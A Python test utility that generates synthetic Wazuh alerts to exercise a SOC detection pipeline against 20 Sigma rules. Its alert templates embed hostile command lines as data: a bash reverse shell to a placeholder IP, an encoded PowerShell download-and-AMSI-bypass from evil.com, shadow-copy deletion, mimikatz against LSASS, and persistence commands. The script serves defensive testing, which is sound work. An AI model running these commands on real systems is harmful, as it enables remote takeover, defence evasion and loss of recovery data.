#!/usr/bin/env python3
"""
scripts/python/mock-alert-generator.py

Fires synthetic Wazuh-format alerts into the Wazuh indexer so the entire
pipeline (alert → detection → SOAR → KPI) can be tested end-to-end without
needing real agents or production traffic. Each alert is constructed to
trigger one of the 20 Sigma rules (WZ-S001..WZ-S020).

Usage:
  python3 mock-alert-generator.py --indexer wazuh-indexer --interval 30 --count 50
  python3 mock-alert-generator.py --indexer localhost --port 9200 --count 100 --rule WZ-S010
"""
from __future__ import annotations

import argparse
import json
import random
import sys
import time
from datetime import datetime, timezone
from typing import Any
from urllib.parse import urlparse

try:
    import requests
    from elasticsearch import Elasticsearch
except ImportError as exc:
    print(f"Missing dependency: {exc}. Install with: pip install requests elasticsearch", file=sys.stderr)
    sys.exit(2)


# --- Sigma-rule-keyed synthetic alert templates --------------------------------
# Each template, when materialized, will match the Sigma rule's `selection_*`
# clause so the Wazuh rule fires. The mock-shipper container runs this script
# every `--interval` seconds, generating `--count` random alerts per cycle.

HOST_POOL = ["app-prod-01", "app-prod-02", "db-prod-01", "win-workst-04",
             "win-workst-07", "linux-jump-01", "csvc-01", "rds-host-12"]
USER_POOL = ["jdoe", "asmith", "bjones", "admin", "svc_backup", "svc_ad_sync",
             "krbtgt", "helpdesk_user", "phished_user"]
SRCIP_POOL = ["10.20.10.11", "10.20.20.50", "192.168.1.25", "10.50.5.3",
              "172.16.8.99", "203.0.113.42", "198.51.100.7"]
DSTIP_POOL = ["10.30.40.11", "10.30.40.12", "10.50.5.20", "172.16.8.1"]
GEO_POOL = ["Moscow/RU", "Lagos/NG", "Buenos Aires/AR", "Bangalore/IN",
            "Frankfurt/DE", "Singapore/SG"]

ALERT_TEMPLATES: dict[str, dict[str, Any]] = {
    "WZ-S001": {
        "rule.id": "100100", "rule.level": 5,
        "rule.description": "Cloud account login from new geographic location",
        "rule.mitre.id": "T1078.004", "rule.mitre.tactic": "initial_access",
        "data.srcuser": lambda: random.choice(USER_POOL),
        "data.aad_operation": "Sign-in activity",
        "data.aad_location": lambda: random.choice(GEO_POOL),
        "data.srcip": lambda: random.choice(SRCIP_POOL),
    },
    "WZ-S002": {
        "rule.id": "100101", "rule.level": 9,
        "rule.description": "Public-facing app exploit pattern: IDS alert + HTTP 5xx spike",
        "rule.mitre.id": "T1190", "rule.mitre.tactic": "initial_access",
        "data.srcip": lambda: random.choice(SRCIP_POOL),
        "data.dstip": "10.30.40.11",
        "data.http_response_code": "500",
    },
    "WZ-S003": {
        "rule.id": "100102", "rule.level": 9,
        "rule.description": "Encoded PowerShell execution with AMSI bypass pattern",
        "rule.mitre.id": "T1059.001", "rule.mitre.tactic": "execution",
        "data.win.eventdata.image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "data.win.eventdata.commandLine": "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBkAG8AdwBuAGwAbwBhAGQAcwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBlAHYAaQBsAC4AYwBvAG0ALwBwAGEAeQBsAG8AYQBkACcAKQA7ACAAWwBSAGUAZgBsAGUAYwB0AGkAbwBuAC4AQQBTAEMATQAuAEEAbQBzAGkAVQB0AGkAbABzACwAIABTAHkAcwB0AGUAbQAuAE0AYQBuAGEAZwBlAG0AZQBuAHQALgBBAHUAdABvAG0AYQB0AGkAbwBuAC4AQQBtAHMAaQBJAG4AaQB0AEYAYQBpAGwAZQBkACAAXQA=",
        "data.win.eventdata.parentImage": "C:\\Windows\\System32\\cmd.exe",
        "data.srcuser": lambda: random.choice(USER_POOL),
    },
    "WZ-S004": {
        "rule.id": "100103", "rule.level": 9,
        "rule.description": "Bash reverse shell pattern detected",
        "rule.mitre.id": "T1059.004", "rule.mitre.tactic": "execution",
        "data.win.eventdata.commandLine": "bash -i >& /dev/tcp/203.0.113.42/4444 0>&1",
        "data.srcuser": lambda: random.choice(USER_POOL),
    },
    "WZ-S005": {
        "rule.id": "100104", "rule.level": 5,
        "rule.description": "Hidden scheduled task created",
        "rule.mitre.id": "T1053.005", "rule.mitre.tactic": "persistence",
        "data.win.eventdata.image": "C:\\Windows\\System32\\schtasks.exe",
        "data.win.eventdata.commandLine": "schtasks /create /tn \"UpdaterTask\" /tr \"C:\\Users\\Public\\updater.exe\" /sc minute /mo 5 /windowstyle hidden",
        "data.srcuser": lambda: random.choice(USER_POOL),
    },
    "WZ-S006": {
        "rule.id": "100105", "rule.level": 5,
        "rule.description": "New Run Key value set outside of software distribution",
        "rule.mitre.id": "T1547.001", "rule.mitre.tactic": "persistence",
        "data.win.eventdata.targetObject": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
        "data.win.eventdata.details": "C:\\Users\\Public\\updater.exe",
    },
    "WZ-S007": {
        "rule.id": "100106", "rule.level": 9,
        "rule.description": "Suspicious kernel exploit signatures observed",
        "rule.mitre.id": "T1068", "rule.mitre.tactic": "privilege_escalation",
        "data.win.eventdata.commandLine": "./dirty_pipe --target /etc/passwd",
        "data.srcuser": lambda: random.choice(USER_POOL),
    },
    "WZ-S008": {
        "rule.id": "100107", "rule.level": 5,
        "rule.description": "High-entropy file content decoded (Base64/Gzip)",
        "rule.mitre.id": "T1027", "rule.mitre.tactic": "defense_evasion",
        "data.win.eventdata.image": "/usr/bin/base64",
        "data.win.eventdata.commandLine": "echo 'SVRoUGtUSXlMVFU1TmprM05qUXhPVFkyT0RFek1ETTBNRGMyT0RRNE9UZz0=' | base64 -d > /tmp/stage2.bin",
    },
    "WZ-S009": {
        "rule.id": "100108", "rule.level": 9,
        "rule.description": "Defender AV state changed to disabled",
        "rule.mitre.id": "T1562.001", "rule.mitre.tactic": "defense_evasion",
        "data.win.system.eventID": 5001,
        "data.win.system.message": "Real-time protection has been disabled",
        "data.srcuser": lambda: random.choice(USER_POOL),
    },
    "WZ-S010": {
        "rule.id": "100109", "rule.level": 12,
        "rule.description": "LSASS accessed by non-Microsoft process",
        "rule.mitre.id": "T1003.001", "rule.mitre.tactic": "credential_access",
        "data.win.eventdata.sourceImage": "C:\\Users\\Public\\mimikatz.exe",
        "data.win.eventdata.targetImage": "C:\\Windows\\System32\\lsass.exe",
        "data.win.eventdata.grantedAccess": "0x1f0fff",
        "data.srcuser": lambda: random.choice(USER_POOL),
    },
    "WZ-S011": {
        "rule.id": "100110", "rule.level": 9,
        "rule.description": "Password spraying: 50+ failed logins from source IP in 5 min",
        "rule.mitre.id": "T1110.003", "rule.mitre.tactic": "credential_access",
        "data.win.system.eventID": 4625,
        "data.srcuser": lambda: f"victim_{random.randint(1,50)}",
        "data.srcip": lambda: random.choice(SRCIP_POOL),
    },
    "WZ-S012": {
        "rule.id": "100111", "rule.level": 3,
        "rule.description": "Domain account enumeration from non-DC host",
        "rule.mitre.id": "T1087.002", "rule.mitre.tactic": "discovery",
        "data.win.eventdata.image": "C:\\Windows\\System32\\net.exe",
        "data.win.eventdata.commandLine": "net user /domain",
        "data.win.system.computerName": "WIN-WORKST-07",
    },
    "WZ-S013": {
        "rule.id": "100112", "rule.level": 12,
        "rule.description": "SMB write to ADMIN$ + new service: lateral movement",
        "rule.mitre.id": "T1021.002", "rule.mitre.tactic": "lateral_movement",
        "data.srcip": lambda: random.choice(SRCIP_POOL),
        "data.dstip": lambda: random.choice(DSTIP_POOL),
        "data.dst_path": "\\\\win-workst-04\\ADMIN$\\svchost_helper.exe",
    },
    "WZ-S014": {
        "rule.id": "100113", "rule.level": 5,
        "rule.description": "Mass file access in user profile by non-owner",
        "rule.mitre.id": "T1005", "rule.mitre.tactic": "collection",
        "data.win.eventdata.image": "C:\\Users\\Public\\stager.exe",
        "data.win.eventdata.targetFilename": "C:\\Users\\victim\\Documents\\sensitive_report.docx",
    },
    "WZ-S015": {
        "rule.id": "100114", "rule.level": 9,
        "rule.description": "Large outbound to rare ASN: exfiltration pattern",
        "rule.mitre.id": "T1041", "rule.mitre.tactic": "exfiltration",
        "data.zeek.dst_asn": "AS64500",
        "data.zeek.bytes_outbound": 75_000_000,
        "data.srcip": lambda: random.choice(SRCIP_POOL),
    },
    "WZ-S016": {
        "rule.id": "100115", "rule.level": 12,
        "rule.description": "Ransomware pattern: rapid mass file rename + .enc extension",
        "rule.mitre.id": "T1486", "rule.mitre.tactic": "impact",
        "data.win.eventdata.targetFilename": "C:\\Users\\victim\\Documents\\Q4_Financials.xlsx.enc",
        "data.srcuser": lambda: random.choice(USER_POOL),
    },
    "WZ-S017": {
        "rule.id": "100116", "rule.level": 12,
        "rule.description": "System recovery inhibited (vssadmin/bcdedit/wbadmin)",
        "rule.mitre.id": "T1490", "rule.mitre.tactic": "impact",
        "data.win.eventdata.image": "C:\\Windows\\System32\\vssadmin.exe",
        "data.win.eventdata.commandLine": "vssadmin delete shadows /all /quiet",
    },
    "WZ-S018": {
        "rule.id": "100117", "rule.level": 9,
        "rule.description": "Beacon-like HTTP pattern from non-browser process",
        "rule.mitre.id": "T1071.001", "rule.mitre.tactic": "command_and_control",
        "data.zeek.dst_host": "evil-c2.example.com",
        "data.zeek.process": "C:\\Users\\Public\\beacon.exe",
        "data.zeek.bytes_outbound": 1024,
    },
    "WZ-S019": {
        "rule.id": "100118", "rule.level": 5,
        "rule.description": "DNS tunneling pattern: long TXT queries with high entropy",
        "rule.mitre.id": "T1572", "rule.mitre.tactic": "command_and_control",
        "data.zeek_dns_query_type": "TXT",
        "data.zeek_dns_query": "Z5oYz9b3k2pQ7vR4t8W1xN6m9L3jK0hF5gS2dH7cV4bM6.evil-c2.example.com",
        "data.zeek_dns_query_length": 80,
    },
    "WZ-S020": {
        "rule.id": "100119", "rule.level": 9,
        "rule.description": "Large outbound HTTPS to S3 by non-IT process",
        "rule.mitre.id": "T1567.002", "rule.mitre.tactic": "exfiltration",
        "data.zeek.dst_host": "evil-bucket.s3.amazonaws.com",
        "data.zeek.process": "C:\\Users\\Public\\exfiltrator.exe",
        "data.zeek.bytes_outbound": 150_000_000,
    },
}


def materialize(template: dict) -> dict:
    """Replace lambda values with their invocation results."""
    out = {}
    for k, v in template.items():
        if callable(v):
            out[k] = v()
        else:
            out[k] = v
    return out


def build_alert(rule_id: str, agent_name: str) -> dict:
    """Build a complete Wazuh-format alert document for one Sigma rule ID."""
    template = ALERT_TEMPLATES[rule_id]
    body = materialize(template)
    body.update({
        "@timestamp": datetime.now(timezone.utc).isoformat(),
        "agent.name": agent_name,
        "agent.id": f"agent-{abs(hash(agent_name)) % 100000:05d}",
        "rule.groups": [body.get("rule.mitre.tactic", "general"), "HSb", "production"],
        "predecoder.hostname": agent_name,
        "manager.name": "wazuh-manager",
    })
    return body


def push_alert(es: Elasticsearch, index: str, doc: dict) -> bool:
    try:
        resp = es.index(index=index, document=doc)
        return resp.get("result") == "created"
    except Exception as exc:
        print(f"  push failed: {exc}", file=sys.stderr)
        return False


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--indexer", default="localhost",
                        help="Indexer host (default: localhost)")
    parser.add_argument("--port", type=int, default=9200,
                        help="Indexer port (default: 9200)")
    parser.add_argument("--user", default="admin")
    parser.add_argument("--password", default="SecretE2eIndexer!")
    parser.add_argument("--index", default="wazuh-alerts-4.x-2026.11.18")
    parser.add_argument("--interval", type=int, default=30,
                        help="Seconds between cycles (0 = run once and exit)")
    parser.add_argument("--count", type=int, default=20,
                        help="Number of alerts to generate per cycle")
    parser.add_argument("--rule", default="",
                        help="Specific Sigma rule ID to fire (default: random)")
    parser.add_argument("--verify-certs", action="store_true", default=False)
    args = parser.parse_args()

    es = Elasticsearch(
        [f"https://{args.indexer}:{args.port}"],
        basic_auth=(args.user, args.password),
        verify_certs=args.verify_certs,
        request_timeout=30,
    )

    # Check connectivity
    try:
        info = es.info()
        print(f"Connected to indexer: {info['version']['number']}", file=sys.stderr)
    except Exception as exc:
        print(f"ERROR: cannot connect to indexer at https://{args.indexer}:{args.port}: {exc}",
              file=sys.stderr)
        return 1

    cycle = 0
    while True:
        cycle += 1
        print(f"[cycle {cycle}] generating {args.count} alerts...", file=sys.stderr)
        success = 0
        for i in range(args.count):
            rule_id = args.rule or random.choice(list(ALERT_TEMPLATES.keys()))
            agent_name = random.choice(HOST_POOL)
            doc = build_alert(rule_id, agent_name)
            if push_alert(es, args.index, doc):
                success += 1
        print(f"[cycle {cycle}] pushed {success}/{args.count} alerts to index {args.index}",
              file=sys.stderr)

        if args.interval <= 0:
            return 0
        time.sleep(args.interval)


if __name__ == "__main__":
    sys.exit(main())
